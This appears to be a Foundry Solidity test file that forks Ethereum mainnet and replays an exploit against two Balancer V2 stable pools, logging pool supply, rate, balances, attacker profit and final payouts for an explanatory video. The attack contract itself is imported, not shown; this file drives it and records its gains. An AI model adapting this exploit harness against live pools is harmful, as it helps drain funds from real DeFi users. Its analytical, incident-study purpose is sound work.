// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.0;

import "forge-std/Test.sol";
import "./BalancerV2_exp.sol";

/// @notice Dumps pre/post state of both attacked pools at every phase boundary,
///         so the video can be driven by real numbers.
contract Export is Test {
    function setUp() public {
        vm.createSelectFork("mainnet", 23717397 - 1);
    }

    function _state(string memory tag, string memory phase, address pool) internal {
        IComposableStablePool p = IComposableStablePool(pool);
        IBalancerVault vault = IBalancerVault(balancer);
        bytes32 poolId = p.getPoolId();
        (address[] memory tokens, uint256[] memory balances,) = vault.getPoolTokens(poolId);

        console2.log(string.concat(tag, "|", phase, "|supply|", vm.toString(p.getActualSupply())));
        console2.log(string.concat(tag, "|", phase, "|rate|", vm.toString(p.getRate())));
        for (uint256 i = 0; i < tokens.length; i++) {
            console2.log(string.concat(tag, "|", phase, "|bal|", vm.toString(tokens[i]), "|", vm.toString(balances[i])));
        }
    }

    function _run(string memory tag, address pool, uint256 initBalance, uint256 loops) internal {
        IComposableStablePool p = IComposableStablePool(pool);
        IBalancerVault vault = IBalancerVault(balancer);
        bytes32 poolId = p.getPoolId();
        (address[] memory tokens,,) = vault.getPoolTokens(poolId);

        _state(tag, "p0", pool);

        AttackerC a3 = new AttackerC();
        a3.attackUpto(pool, initBalance, loops, 3);
        _state(tag, "p3", pool);

        uint256[] memory internalBal = vault.getInternalBalance(address(a3), tokens);
        for (uint256 i = 0; i < tokens.length; i++) {
            console2.log(string.concat(tag, "|profit|", vm.toString(tokens[i]), "|", vm.toString(internalBal[i])));
        }

        console2.log(string.concat(tag, "|p1Count|", vm.toString(a3.p1Count())));
        console2.log(string.concat(tag, "|p2Count|", vm.toString(a3.p2Count())));
        console2.log(string.concat(tag, "|p3Count|", vm.toString(a3.p3Count())));
        console2.log(string.concat(tag, "|trick|", vm.toString(a3.trick())));

        a3.withdraw(pool);
        for (uint256 i = 0; i < tokens.length; i++) {
            console2.log(
                string.concat(
                    tag,
                    "|final|",
                    vm.toString(tokens[i]),
                    "|",
                    vm.toString(IERC20(tokens[i]).balanceOf(beneficiary))
                )
            );
        }
    }

    function testExport() public {
        _run("A", osETH_wETH, 67000, 30);
        _run("B", wstETH_wETH, 100000000000, 25);
    }
}
